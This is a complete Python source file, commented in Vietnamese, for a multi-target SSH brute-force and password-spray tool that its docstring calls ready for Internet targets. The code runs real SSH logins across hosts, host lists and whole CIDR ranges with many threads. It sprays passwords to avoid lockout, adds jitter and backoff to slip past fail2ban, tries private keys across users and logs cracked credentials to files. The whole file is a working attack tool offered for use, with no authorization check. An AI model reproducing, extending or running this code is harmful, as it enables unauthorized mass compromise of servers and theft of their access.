#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
KICH BAN 1 - SSH brute-force / password spray, san sang cho target Internet.

Khac ban trong bao cao (itertools doan tung ky tu, khong lien quan SSH):
  - Moi lan thu la mot phien SSH that (TCP -> KEX -> auth_password -> chay `id`)
  - Da muc tieu: host:port, file danh sach, CIDR (/24 -> 254 host)
  - High concurrency: nhieu thread moi host, nhieu host song song
  - 3 che do: combo (user x pass), spray (pass x user), userpass
  - Rate limiter toan cuc + jitter + backoff khi host bat dau chan (fail2ban)
  - Tu dung host khi bi drop lien tuc, tiep tuc host khac
  - Resume: doc file hits cu, bo qua cap host:user da tim thay
  - Ghi hit ngay (JSONL + txt), bao cao tong ket, exit code

Vi du:
  # 1 host, wordlist
  python3 k1_bruteforce_ssh.py 203.0.113.10 -u root -u admin -P words.txt -t 32 --rate 20

  # nhieu host + spray (1 mat khau cho nhieu user, tranh lockout)
  python3 k1_bruteforce_ssh.py --targets hosts.txt -U users.txt --password 'Summer2026!' \
      --mode spray -t 16 --host-parallel 8

  # quet ca dai /24
  python3 k1_bruteforce_ssh.py 203.0.113.0/24 -p 22 -u root -P words.txt -t 24 --host-parallel 16

  # thu private key tren nhieu user
  python3 k1_bruteforce_ssh.py 203.0.113.10 -U users.txt --key id_rsa
"""
from __future__ import annotations

import argparse
import concurrent.futures
import ipaddress
import itertools
import json
import os
import random
import socket
import sys
import threading
import time
from dataclasses import dataclass, field
from typing import Iterator, Optional

try:
    import paramiko
except ImportError:
    sys.stderr.write("[-] Thieu paramiko. Cai: pip install paramiko\n")
    raise SystemExit(2)

VERSION = "2.0"


# --------------------------------------------------------------------------- #
# Helpers
# --------------------------------------------------------------------------- #
def eprint(*a, **k):
    print(*a, file=sys.stderr, **k)


def load_lines(path: str) -> list[str]:
    out, seen = [], set()
    with open(path, "r", encoding="utf-8", errors="replace") as fh:
        for raw in fh:
            line = raw.strip()
            if not line or line.startswith("#"):
                continue
            if line not in seen:
                seen.add(line)
                out.append(line)
    return out


class RateLimiter:
    """Gioi han so lan thu/giay tren toan bo (moi host). 0 = khong gioi han."""

    def __init__(self, rate: float):
        self.interval = 1.0 / rate if rate and rate > 0 else 0.0
        self._lock = threading.Lock()
        self._next = 0.0

    def wait(self) -> None:
        if not self.interval:
            return
        with self._lock:
            now = time.monotonic()
            slot = max(self._next, now)
            self._next = slot + self.interval
        delay = slot - time.monotonic()
        if delay > 0:
            time.sleep(delay)


@dataclass
class Config:
    threads_per_host: int = 16
    host_parallel: int = 4
    rate: float = 0.0
    delay: float = 0.0
    jitter: float = 0.0
    timeout: float = 10.0
    retries: int = 1
    max_attempts_per_host: int = 0
    stop_on_hit: bool = True
    mode: str = "combo"
    dead_after: int = 15          # so loi mang lien tiep truoc khi bo host
    max_time: float = 0.0
    output: str = "ssh_hits.jsonl"
    hits_txt: str = "ssh_hits.txt"
    report: str = ""
    skip_existing: bool = True
    limiter: RateLimiter = field(default_factory=lambda: RateLimiter(0))


@dataclass
class HostResult:
    host: str
    port: int
    ip: str = ""
    banner: str = ""
    attempts: int = 0
    hits: list = field(default_factory=list)
    errors: dict = field(default_factory=dict)
    status: str = "pending"
    start: float = 0.0
    elapsed: float = 0.0

    def to_dict(self) -> dict:
        return {
            "host": self.host, "port": self.port, "ip": self.ip,
            "banner": self.banner, "attempts": self.attempts,
            "hits": self.hits, "errors": self.errors,
            "status": self.status, "elapsed": round(self.elapsed, 2),
        }


class HitStore:
    def __init__(self, cfg: Config):
        self.cfg = cfg
        self.lock = threading.Lock()
        self.seen: set[tuple[str, str]] = set()
        if cfg.skip_existing and os.path.exists(cfg.output):
            try:
                with open(cfg.output, "r", encoding="utf-8") as fh:
                    for line in fh:
                        try:
                            rec = json.loads(line)
                            self.seen.add((rec.get("host", ""), rec.get("user", "")))
                        except Exception:
                            continue
                if self.seen:
                    print(f"[*] Resume: bo qua {len(self.seen)} cap host:user da co trong {cfg.output}")
            except Exception:
                pass

    def already(self, host: str, user: str) -> bool:
        with self.lock:
            return (host, user) in self.seen

    def write(self, host: str, port: int, user: str, password: str,
              evidence: str) -> None:
        rec = {"ts": time.strftime("%Y-%m-%dT%H:%M:%S"), "host": host,
               "port": port, "user": user, "password": password,
               "evidence": evidence}
        with self.lock:
            self.seen.add((host, user))
            with open(self.cfg.output, "a", encoding="utf-8") as fh:
                fh.write(json.dumps(rec, ensure_ascii=False) + "\n")
                fh.flush()
                os.fsync(fh.fileno())
            with open(self.cfg.hits_txt, "a", encoding="utf-8") as fh:
                fh.write(f"{user}:{password}@{host}:{port}\n")
                fh.flush()


# --------------------------------------------------------------------------- #
# SSH primitives
# --------------------------------------------------------------------------- #
def grab_banner(ip: str, port: int, timeout: float) -> str:
    with socket.create_connection((ip, port), timeout=timeout) as s:
        s.settimeout(timeout)
        try:
            data = s.recv(256)
        except socket.timeout:
            data = b""
    return data.decode("utf-8", "replace").strip()


def try_password(ip: str, port: int, user: str, password: str,
                 timeout: float) -> tuple[bool, str, str]:
    """Tra ve (ok, evidence, reason). reason rong khi ok."""
    sock = transport = None
    try:
        sock = socket.create_connection((ip, port), timeout=timeout)
        sock.settimeout(timeout)
        try:
            sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        except OSError:
            pass
        transport = paramiko.Transport(sock)
        transport.banner_timeout = timeout
        transport.auth_timeout = timeout
        transport.start_client(timeout=timeout)
        if not transport.is_active():
            return False, "", "handshake-failed"
        transport.auth_password(user, password)

        who = ""
        try:
            chan = transport.open_session(timeout=timeout)
            chan.settimeout(timeout)
            chan.exec_command("id -un 2>/dev/null || whoami")
            data = chan.makefile("r", -1).read()
            if isinstance(data, bytes):
                data = data.decode("utf-8", "replace")
            who = data.strip()
            chan.close()
        except Exception as exc:
            return True, f"auth-ok (exec: {type(exc).__name__})", ""
        return True, who or "auth-ok", ""

    except paramiko.AuthenticationException:
        return False, "", "auth-failed"
    except paramiko.BadAuthenticationType as exc:
        return False, "", f"password-auth-disabled:{exc.allowed_types}"
    except paramiko.ssh_exception.NoValidConnectionsError:
        return False, "", "network:no-connection"
    except (socket.timeout, TimeoutError):
        return False, "", "network:timeout"
    except (ConnectionResetError, ConnectionRefusedError, OSError) as exc:
        return False, "", f"network:{exc.__class__.__name__}"
    except paramiko.SSHException as exc:
        msg = str(exc)
        if "banner" in msg.lower():
            return False, "", "banner-error"
        return False, "", f"ssh:{msg[:60]}"
    finally:
        for obj in (transport, sock):
            if obj is not None:
                try:
                    obj.close()
                except Exception:
                    pass


def try_key(ip: str, port: int, user: str, pkey, timeout: float) -> bool:
    sock = transport = None
    try:
        sock = socket.create_connection((ip, port), timeout=timeout)
        sock.settimeout(timeout)
        transport = paramiko.Transport(sock)
        transport.banner_timeout = timeout
        transport.auth_timeout = timeout
        transport.start_client(timeout=timeout)
        transport.auth_publickey(user, pkey)
        return transport.is_authenticated()
    except Exception:
        return False
    finally:
        for obj in (transport, sock):
            if obj is not None:
                try:
                    obj.close()
                except Exception:
                    pass


# --------------------------------------------------------------------------- #
# Targets / credentials
# --------------------------------------------------------------------------- #
def parse_targets(args) -> list[tuple[str, int, str]]:
    """Tra ve list (display_host, port, ip)."""
    raw: list[str] = [args.target] if args.target else []
    if args.targets_file:
        raw += load_lines(args.targets_file)

    out, seen = [], set()
    for item in raw:
        item = item.strip()
        if not item:
            continue
        if "://" in item:
            item = item.split("://", 1)[1]
        item = item.split("/", 1)[0] if not _is_cidr(item) else item
        port = args.port
        if ":" in item and not _is_cidr(item):
            host, p = item.rsplit(":", 1)
            if p.isdigit():
                item, port = host, int(p)

        if _is_cidr(item):
            net = ipaddress.ip_network(item, strict=False)
            if net.num_addresses > 65536:
                eprint(f"[!] Bo qua {item}: qua lon (> /16)")
                continue
            for ip in net.hosts():
                key = (str(ip), port)
                if key not in seen:
                    seen.add(key)
                    out.append((str(ip), port, str(ip)))
        else:
            key = (item, port)
            if key in seen:
                continue
            seen.add(key)
            try:
                ip = socket.gethostbyname(item)
            except Exception as exc:
                eprint(f"[!] Khong resolve duoc {item}: {exc}")
                continue
            out.append((item, port, ip))
    return out


def _is_cidr(s: str) -> bool:
    try:
        ipaddress.ip_network(s, strict=False)
        return "/" in s
    except ValueError:
        return False


def iter_creds(users: list[str], passwords: list[str], mode: str) -> Iterator[tuple[str, str]]:
    if mode == "spray":
        return ((u, p) for p in passwords for u in users)
    if mode == "userpass":
        return ((u, p) for u in users for p in passwords)
    return itertools.product(users, passwords)


# --------------------------------------------------------------------------- #
# Per-host cracker
# --------------------------------------------------------------------------- #
class HostCracker:
    def __init__(self, host: str, port: int, ip: str, cfg: Config,
                 hits: HitStore, creds_factory, stop_event: threading.Event):
        self.host, self.port, self.ip = host, port, ip
        self.cfg, self.hits, self.stop_event = cfg, hits, stop_event
        self.creds_factory = creds_factory
        self.result = HostResult(host=host, port=port, ip=ip)
        self._lock = threading.Lock()
        self._consecutive_net_err = 0

    def _record(self, ok: bool, ev: str, reason: str) -> None:
        with self._lock:
            self.result.attempts += 1
            if ok:
                self.result.hits.append(f"{self.result.attempts}:{ev}")
            elif reason:
                self.result.errors[reason] = self.result.errors.get(reason, 0) + 1

    def _note_net_error(self, reason: str) -> float:
        """Backoff khi host bat dau chan. Tra ve so giay da nghi."""
        if not reason.startswith(("network:", "banner-error", "handshake-failed")):
            with self._lock:
                self._consecutive_net_err = 0
            return 0.0
        with self._lock:
            self._consecutive_net_err += 1
            n = self._consecutive_net_err
        if n < 3:
            return 0.0
        sleep_s = min(2 ** (n - 3), 15) * random.uniform(0.8, 1.2)
        if n >= self.cfg.dead_after:
            return -1.0
        time.sleep(sleep_s)
        return sleep_s

    def run(self) -> HostResult:
        self.result.start = time.monotonic()
        t0 = self.result.start

        # 1) banner check
        try:
            self.result.banner = grab_banner(self.ip, self.port, self.cfg.timeout)
        except Exception as exc:
            self.result.status = f"unreachable:{type(exc).__name__}"
            self.result.elapsed = time.monotonic() - t0
            return self.result
        if not self.result.banner.startswith("SSH-"):
            self.result.status = "not-ssh"
            self.result.elapsed = time.monotonic() - t0
            return self.result

        # 2) tai lai danh sach creds cho host nay (iterator rieng)
        creds = self.creds_factory()
        cred_lock = threading.Lock()

        def next_cred() -> Optional[tuple[str, str]]:
            with cred_lock:
                try:
                    return next(creds)
                except StopIteration:
                    return None

        local_stop = threading.Event()

        def worker() -> None:
            while not self.stop_event.is_set() and not local_stop.is_set():
                if self.cfg.max_attempts_per_host and \
                        self.result.attempts >= self.cfg.max_attempts_per_host:
                    return
                self.cfg.limiter.wait()
                if self.cfg.jitter:
                    time.sleep(random.uniform(0, self.cfg.jitter))
                cred = next_cred()
                if cred is None:
                    return
                user, password = cred

                ok, ev, reason = try_password(self.ip, self.port, user,
                                              password, self.cfg.timeout)
                if ok:
                    self._record(True, ev, "")
                    if not self.hits.already(self.host, user):
                        self.hits.write(self.host, self.port, user, password, ev)
                        with self._lock:
                            print(f"\n[+] HIT {self.host}:{self.port} {user}:{password} ({ev})")
                    if self.cfg.stop_on_hit:
                        local_stop.set()
                    continue

                self._record(False, "", reason)
                wait = self._note_net_error(reason)
                if wait < 0:
                    local_stop.set()
                    self.result.status = "blocked/rate-limited"
                    return
                if self.cfg.delay:
                    time.sleep(self.cfg.delay)

        threads = [threading.Thread(target=worker, daemon=True)
                   for _ in range(max(1, self.cfg.threads_per_host))]
        for t in threads:
            t.start()
        for t in threads:
            t.join()

        self.result.elapsed = time.monotonic() - t0
        if self.result.status == "pending":
            if self.result.hits:
                self.result.status = "hit"
            elif self.result.status != "blocked/rate-limited":
                self.result.status = "exhausted"
        return self.result


# --------------------------------------------------------------------------- #
# Runner
# --------------------------------------------------------------------------- #
def run(args) -> int:
    cfg = Config(
        threads_per_host=args.threads,
        host_parallel=args.host_parallel,
        rate=args.rate,
        delay=args.delay,
        jitter=args.jitter,
        timeout=args.timeout,
        retries=args.retries,
        max_attempts_per_host=args.max_attempts_per_host,
        stop_on_hit=not args.no_stop,
        mode=args.mode,
        max_time=args.max_time,
        output=args.output,
        hits_txt=args.hits_txt,
        report=args.report,
        skip_existing=not args.no_resume,
    )
    cfg.limiter = RateLimiter(cfg.rate)

    targets = parse_targets(args)
    if not targets:
        eprint("[-] Khong co target hop le")
        return 2

    users = list(dict.fromkeys((args.user or []) +
                               (load_lines(args.users_file) if args.users_file else [])))
    if not users:
        eprint("[-] Can it nhat 1 username (-u/-U)")
        return 2

    # Key mode
    if args.key:
        try:
            pkey = paramiko.PKey.from_path(os.path.expanduser(args.key),
                                           passphrase=args.key_passphrase)
        except Exception as exc:
            eprint(f"[-] Khong doc duoc key: {exc}")
            return 2
        hits = HitStore(cfg)
        print(f"[*] Key mode: thu {args.key} tren {len(users)} user x {len(targets)} host")
        found = 0
        for host, port, ip in targets:
            for user in users:
                if try_key(ip, port, user, pkey, cfg.timeout):
                    print(f"[+] KEY OK {host}:{port} user={user}")
                    hits.write(host, port, user,
                               f"<key:{os.path.basename(args.key)}>", "key-auth")
                    found += 1
        return 0 if found else 1

    passwords = list(dict.fromkeys((args.password or []) +
                                   (load_lines(args.passwords_file) if args.passwords_file else [])))
    if not passwords:
        eprint("[-] Can wordlist (-P) hoac --password")
        return 2

    total_per_host = len(users) * len(passwords)
    if cfg.max_attempts_per_host:
        total_per_host = min(total_per_host, cfg.max_attempts_per_host)

    print(f"[*] {len(targets)} target | {cfg.threads_per_host} thread/host x "
          f"{cfg.host_parallel} host song song | toi da {total_per_host} lan/host | "
          f"mode={cfg.mode} | rate={cfg.rate or 'unlimited'}")

    hits = HitStore(cfg)
    stop_event = threading.Event()
    results: list[HostResult] = []
    t_start = time.monotonic()

    def creds_factory():
        return iter_creds(users, passwords, cfg.mode)

    def guard() -> None:
        if cfg.max_time and time.monotonic() - t_start >= cfg.max_time:
            stop_event.set()

    def run_host(target: tuple[str, int, str]) -> HostResult:
        host, port, ip = target
        if stop_event.is_set():
            res = HostResult(host=host, port=port, ip=ip)
            res.status = "skipped"
            return res
        return HostCracker(host, port, ip, cfg, hits, creds_factory,
                           stop_event).run()

    pool = concurrent.futures.ThreadPoolExecutor(max_workers=max(1, cfg.host_parallel))
    futures = {pool.submit(run_host, t): t for t in targets}

    # monitor tien do
    last_print = 0.0
    try:
        while futures:
            guard()
            done = [f for f in futures if f.done()]
            for f in done:
                res = f.result()
                results.append(res)
                del futures[f]
                if res.status not in ("skipped",):
                    print(f"[{res.status:<18}] {res.host}:{res.port} "
                          f"attempts={res.attempts} hits={len(res.hits)} "
                          f"{res.elapsed:.1f}s")
            now = time.monotonic()
            if now - last_print >= 2.0 and futures:
                last_print = now
                att = sum(r.attempts for r in results)
                hit = sum(len(r.hits) for r in results)
                done_n = len(results)
                sys.stdout.write(f"\r[*] {done_n}/{len(targets)} host | "
                                 f"{att} lan thu | {hit} hit | "
                                 f"{att / max(now - t_start, 1e-9):.1f} lan/s   ")
                sys.stdout.flush()
            if stop_event.is_set() and not futures:
                break
            time.sleep(0.1)
    except KeyboardInterrupt:
        eprint("\n[!] Ctrl+C - dung (cho thread hien tai ket thuc)")
        stop_event.set()
    finally:
        pool.shutdown(wait=False, cancel_futures=True)

    sys.stdout.write("\r" + " " * 90 + "\r")

    # tong ket
    total_att = sum(r.attempts for r in results)
    total_hits = sum(len(r.hits) for r in results)
    dt = time.monotonic() - t_start
    print(f"\n[*] Hoan tat {len(results)}/{len(targets)} host trong {dt:.1f}s | "
          f"{total_att} lan thu ({total_att / max(dt, 1e-9):.1f}/s) | {total_hits} hit")

    hits_rows = [r for r in results if r.hits]
    if hits_rows:
        print("\n[+] KET QUA:")
        for r in hits_rows:
            print(f"    {r.host}:{r.port} -> {len(r.hits)} cred "
                  f"(chi tiet trong {cfg.output})")

    if cfg.report:
        with open(cfg.report, "w", encoding="utf-8") as fh:
            json.dump([r.to_dict() for r in results], fh, ensure_ascii=False, indent=2)
        print(f"[*] Bao cao: {cfg.report}")

    # phan loai loi tong hop
    errs: dict[str, int] = {}
    for r in results:
        for k, v in r.errors.items():
            errs[k] = errs.get(k, 0) + v
    if errs:
        top = sorted(errs.items(), key=lambda kv: -kv[1])[:8]
        print("[*] Loi: " + ", ".join(f"{k}={v}" for k, v in top))
        if any(k.startswith("password-auth-disabled") for k in errs):
            eprint("[!] Co host tat PasswordAuthentication -> thu --key")

    return 0 if total_hits else 1


# --------------------------------------------------------------------------- #
# CLI
# --------------------------------------------------------------------------- #
def build_parser() -> argparse.ArgumentParser:
    p = argparse.ArgumentParser(
        description="Kich ban 1: SSH brute-force/spray da muc tieu, san sang Internet.",
        formatter_class=argparse.ArgumentDefaultsHelpFormatter)
    p.add_argument("target", nargs="?", help="host/IP/CIDR (vd 1.2.3.4, 1.2.3.0/24)")
    p.add_argument("--targets-file", help="file danh sach target (host[:port], CIDR)")
    p.add_argument("-p", "--port", type=int, default=22)
    p.add_argument("-u", "--user", action="append", help="username (lap lai duoc)")
    p.add_argument("-U", "--users-file")
    p.add_argument("-P", "--passwords-file")
    p.add_argument("--password", action="append", help="mat khau don le (lap lai duoc)")
    p.add_argument("--mode", choices=["combo", "spray", "userpass"], default="combo",
                   help="combo=user x pass, spray=pass x user, userpass=user->het pass")
    p.add_argument("-t", "--threads", type=int, default=16, help="thread moi host")
    p.add_argument("--host-parallel", type=int, default=4, help="so host xu ly song song")
    p.add_argument("--rate", type=float, default=0, help="lan thu/giay toan cuc (0=unlimited)")
    p.add_argument("--delay", type=float, default=0.0, help="nghi moi lan thu (giay)")
    p.add_argument("--jitter", type=float, default=0.0, help="random them 0..N giay")
    p.add_argument("--timeout", type=float, default=10.0)
    p.add_argument("--retries", type=int, default=1, help="(giu cho tuong thich)")
    p.add_argument("--max-attempts-per-host", type=int, default=0)
    p.add_argument("--max-time", type=float, default=0, help="dung toan bo sau N giay")
    p.add_argument("--dead-after", type=int, default=15,
                   help="bo host sau N loi mang lien tiep (fail2ban)")
    p.add_argument("--no-stop", dest="no_stop", action="store_true",
                   help="khong dung host khi da tim thay cred")
    p.add_argument("--no-resume", dest="no_resume", action="store_true",
                   help="khong bo qua cap host:user da co trong file hits")
    p.add_argument("-o", "--output", default="ssh_hits.jsonl")
    p.add_argument("--hits-txt", default="ssh_hits.txt")
    p.add_argument("--report", default="", help="ghi bao cao JSON tong ket ra file")
    p.add_argument("--key", help="private key (thay cho password)")
    p.add_argument("--key-passphrase")
    p.add_argument("--version", action="version", version=f"%(prog)s {VERSION}")
    return p


def main() -> int:
    args = build_parser().parse_args()
    if not args.target and not args.targets_file:
        eprint("[-] Can target hoac --targets-file")
        return 2
    args.dead_after = max(args.dead_after, 3)
    return run(args)


if __name__ == "__main__":
    try:
        raise SystemExit(main())
    except KeyboardInterrupt:
        eprint("\n[!] Da huy.")
        raise SystemExit(130)
